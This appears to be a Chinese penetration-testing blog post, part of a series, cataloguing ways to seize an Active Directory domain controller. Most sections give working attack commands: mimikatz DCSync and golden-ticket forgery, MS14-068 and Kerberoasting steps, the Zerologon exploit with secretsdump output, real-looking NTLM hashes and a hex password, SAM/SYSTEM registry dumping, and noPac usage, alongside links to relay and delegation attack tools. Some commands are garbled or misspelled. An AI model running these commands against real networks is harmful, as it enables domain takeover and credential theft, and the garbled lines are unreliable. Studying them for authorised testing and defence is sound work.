---
title: "域渗透 04：获取域控权限"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "汇总获取域控权限的常见路径，包括 SYSVOL、Kerberos 黄金/白银票据、SPN 扫描、NTLM relay、Kerberos 委派、zerologon 与 CVE-2021-42278/42287。"
cover: assets/covers/9.webp
draft: false
---

## 获取域控的方法

### SYSVOL

SYSVOL是指存储域公共文件服务器副本的共享文件夹，它们在域中所有的域控制器之间复制。 Sysvol文件夹是安装AD时创建的，它用来存放GPO、Script等信息。同时，存放在Sysvol文件夹中的信息，会复制到域中所有DC上。 相关阅读:

- [寻找SYSVOL里的密码和攻击GPP（组策略偏好）](http://www.freebuf.com/vuls/92016.html)
- [Windows Server 2008 R2之四管理Sysvol文件夹](http://blog.51cto.com/ycrsjxy/203095)
- [SYSVOL中查找密码并利用组策略首选项](https://adsecurity.org/?p=2288)
- [利用SYSVOL还原组策略中保存的密码](https://xz.aliyun.com/t/1653)

### MS14-068 Kerberos

```
python ms14-068.py -u 域用户@域名 -p 密码 -s 用户SID -d 域主机
```

利用mimikatz将工具得到的 `TGT_domainuser@SERVER.COM.ccache` 写入内存，创建缓存证书：

```
mimikatz.exe "kerberos::ptc c:TGT_darthsidious@pentest.com.ccache" exit
net use k: \pentest.comc$
```

相关阅读 :

- [Kerberos的工具包PyKEK](http://adsecurity.org/?p=676)
- [深入解读MS14-068漏洞](http://www.freebuf.com/vuls/56081.html)
- [Kerberos的安全漏洞](https://adsecurity.org/?p=541)

### SPN扫描

Kerberoast可以作为一个有效的方法从Active Directory中以普通用户的身份提取服务帐户凭据，无需向目标系统发送任何数据包。 SPN是服务在使用Kerberos身份验证的网络上的唯一标识符。它由服务类，主机名和端口组成。在使用Kerberos身份验证的网络中，必须在内置计算机帐户（如NetworkService或LocalSystem）或用户帐户下为服务器注册SPN。对于内部帐户，SPN将自动进行注册。但是，如果在域用户帐户下运行服务，则必须为要使用的帐户的手动注册SPN。 SPN扫描的主要好处是，SPN扫描不需要连接到网络上的每个IP来检查服务端口，SPN通过LDAP查询向域控执行服务发现，SPN查询是Kerberos的票据行为一部分，因此比较难检测SPN扫描。 相关阅读 :

- [非扫描式的SQL Server发现](https://blog.netspi.com/locate-and-attack-domain-sql-servers-without-scanning/)
- [SPN扫描](https://adsecurity.org/?p=1508)
- [扫描SQLServer的脚本](https://github.com/PyroTek3/PowerShell-AD-Recon)

### Kerberos的黄金门票

在域上抓取的哈希

```
lsadump::dcsync /domain:pentest.com /user:krbtgt

kerberos::purge

kerberos::golden /admin:administrator /domain:域 /sid:SID /krbtgt:hash值
/ticket:adinistrator.kiribi

kerberos::ptt administrator.kiribi

kerberos::tgt

net use k: \pnet use k: \pentest.comc$
```

相关阅读 :

- [https://adsecurity.org/?p=1640](https://adsecurity.org/?p=1640)
- [域服务账号破解实践](http://bobao.360.cn/learning/detail/3564.html)
- [Kerberos的认证原理](https://blog.csdn.net/wulantian/article/details/42418231)
- [深刻理解windows安全认证机制ntlm＆Kerberos](https://klionsec.github.io/2016/08/10/ntlm-kerberos/)

### Kerberos的银票务

黄金票据和白银票据的一些区别： Golden Ticket：伪造`TGT`，可以获取`任何Kerberos`服务权限 银票：伪造TGS，`只能访问指定的服务` 加密方式不同： Golden Ticket由`krbtgt`的hash加密 Silver Ticket由`服务账号`（通常为计算机账户）Hash加密 认证流程不同： 金票在使用的过程需要同域控通信 银票在使用的过程不需要同域控通信 相关阅读 :

- [攻击者如何使用Kerberos的银票来利用系统](https://adsecurity.org/?p=2011)
- 域渗透——Pass The Ticket（原文链接已损坏）

### 域服务账号破解

与上面SPN扫描类似的原理 [https://github.com/nidem/kerberoast](https://github.com/nidem/kerberoast) 获取所有用作SPN的帐户

```
setspn -T PENTEST.com -Q */*
```

从Mimikatz的RAM中提取获得的门票

```
kerberos::list /export
```

用rgsrepcrack破解

```
tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### 凭证盗窃

从搜集的密码里面找管理员的密码

### NTLM relay

- [One API call away from Domain Admin](https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin/)
- [privexchange](https://github.com/dirkjanm/privexchange/)
- [Exchange2domain](https://github.com/ridter/exchange2domain)

用于主动让目标机器发起NTLM请求的方法：

- [printerbug](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py)
- [PetitPotam](https://github.com/topotam/PetitPotam)

Relay LDAP:

- [CVE-2019-1040-dcpwn](https://github.com/Ridter/CVE-2019-1040-dcpwn)

Relay AD CS/PKI:

- [AD CS/PKI template exploit](https://www.bussink.net/ad-cs-exploit-via-petitpotam-from-0-to-domain-domain/)

集成几个利用的工具：

- [Relayx](https://github.com/Ridter/Relayx)

内网445端口转发：

- [PortBender](https://github.com/praetorian-inc/PortBender)

### Kerberos委派

- [Wagging-the-Dog.html](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
- [s4u2pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [Attacking Kerberos Delegation](https://xz.aliyun.com/t/2931)
- [用打印服务获取域控](https://adsecurity.org/?p=4056)
- [Computer Takeover](https://www.harmj0y.net/blog/activedirectory/a-case-study-in-wagging-the-dog-computer-takeover/)
- [Combining NTLM Relaying and Kerberos delegation](https://dirkjanm.io/worst-of-both-worlds-ntlm-relaying-and-kerberos-delegation/)
- [CVE-2019-1040](https://dirkjanm.io/exploiting-CVE-2019-1040-relay-vulnerabilities-for-rce-and-domain-admin/)

### 地址解析协议

实在搞不定再搞ARP

### zerologon漏洞

```
python3 cve-2020-1472-exploit.py <MACHINE_BIOS_NAME> <ip>

secretsdump.py <DOMAIN>/<MACHINE_BIOS_NAME>\$@<IP> -no-pass -just-dc-user "Administrator"

secretsdump.py -hashes :<HASH_admin> <DOMAIN>/Administrator@<IP>

python3 restorepassword.py -target-ip <IP> <DOMAIN>/<MACHINE_BIOS_NAME>@<MACHINE_BIOS_NAME> -hexpass <HEXPASS>
```

[CVE-2020-1472的分析与复现 (0range-x.github.io)](https://0range-x.github.io/2021/11/22/CVE-2020-1472/)

**1、利用Mimikatz **check

```
lsadump::zerologon /target:dc1.exploit.local /account:dc1$
```

**exploit**

```
lsadump::zerologon /target:dc1.exploit.local /account:dc1$ /exploit
```

**dcsync**

```
lsadump::dcsync /dc:dc1.exploit.local /authuser:dc1$ /authdomain:exploit.local /authpassword:"" /domain:exploit.local /authntlm /user:krbtgt
```

**restore**

```
lsadump::postzerologon /target:conttosson.locl /account:dc$
```

**2、利用impacket：**

- 取目标主机名+IP
- install 修改版本的impacket
- Exp

```
python cve-2020-1472-exploit.py DC2008 10.211.55.200
```

![zerologon 运行结果](./images/domain-pen-04/zerologon-1.png)

```python
secretsdump.py -no-pass cgdomain.com/'DC2008$'@10.211.55.200 -history -just-dc-user administrator
secretsdump.py -no-pass cgdomain.com/administrator@10.211.55.200 -hashes aad3b435b51404eeaad3b435b51404ee:3add1560657a19b3166247eb3eb149ae
```

![secretsdump 导出结果](./images/domain-pen-04/zerologon-2.png)

获取到旧的密码明文hex，还原

```
python restorepassword.py cgdomain.com/DC2008@DC2008 -target-ip 10.211.55.200 -hexpass 59958639cbdd4523de5d42b01adb0e256e0d39aef14c8eef31f4c078862109f253bbb7b3817ab123d013856c028fa4993f5f5b9a830a3a98d87483b29df3fb55082a1f464b19220a2c04f6605d2d321a04afbb551f8f19a13d399f9f5af2aa23c5b76b49001033516fefd90cb0348256e8282b22cbf9e70d82a8b8d2916d578246e288af3af727533d36ad8950fe1c513771377d98a947c4a8eae2b581a74b6687a2e533b7e89e8d03c2e6c2123d519489869a6e33d3a8884be33107060b62e2852502261f48c097ddb68750cc55b7688cc951441cf02989a307f55c008e978edbaf31766d17b53505016c7580cb480b
```

![restorepassword 还原结果](./images/domain-pen-04/zerologon-3.png)

恢复方法2

通过wmic, pass the hash 拿到域控制器中的本地管理员权限(域管)

```
wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:8adfc85c3490040e942ae1e6c68f645e test.local/Administrator@10.211.55.38
```

然后分别执行,拷贝本机中SAM数据库到本地

```
- reg save HKLM\SYSTEM system.save
- reg save HKLM\SAM sam.save
- reg save HKLM\SECURITY security.save
- get system.save
- get sam.save
- get security.save
- del /f system.save
- del /f sam.save
- del /f security.save
```

提取明文hash

```
secretsdump.py -sam sam.save -system system.save -security security.save LOCAL
```

然后恢复。

### CVE-2021-42278 && CVE-2021-42287

[sam-the-admin](https://github.com/WazeHell/sam-the-admin)

[noPac: CVE-2021-42287/CVE-2021-42278](https://github.com/cube0x0/noPac)

```
./noPac.exe -domain dc.com -user username -pass 'password' /dc owa.dc.com
/mAccount mAusername /mPassword password /service cifs /ptt
```